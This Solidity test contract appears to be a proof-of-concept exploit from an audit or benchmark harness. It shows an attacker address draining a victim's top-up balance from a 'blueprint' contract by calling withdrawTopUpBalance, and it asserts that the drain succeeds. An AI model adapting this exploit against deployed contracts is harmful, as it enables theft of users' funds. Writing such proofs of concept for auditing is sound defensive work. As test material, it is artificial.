// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9006_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xB0B);
        address attacker = address(0xBAD);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Admin enables the token for top-ups (normal setup).
        blueprint.addPaymentAddress(address(mockToken));

        uint256 A = 100e18;
        mockToken.mint(victim, A);

        // Victim approves exactly A and tops up A.
        vm.prank(victim);
        mockToken.approve(address(blueprint), A);
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), A);

        // Exact approval is fully consumed by userTopUp.
        assertEq(mockToken.allowance(victim, address(blueprint)), 0, "allowance not consumed");

        // Attacker attempts to drain via the claimed function.
        bytes memory data = abi.encodeWithSignature(
            "withdrawTopUpBalance(address,uint256,address)", address(mockToken), A, victim
        );
        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(data);
        assertTrue(ok, "withdrawTopUpBalance drain did not succeed");
    }
}
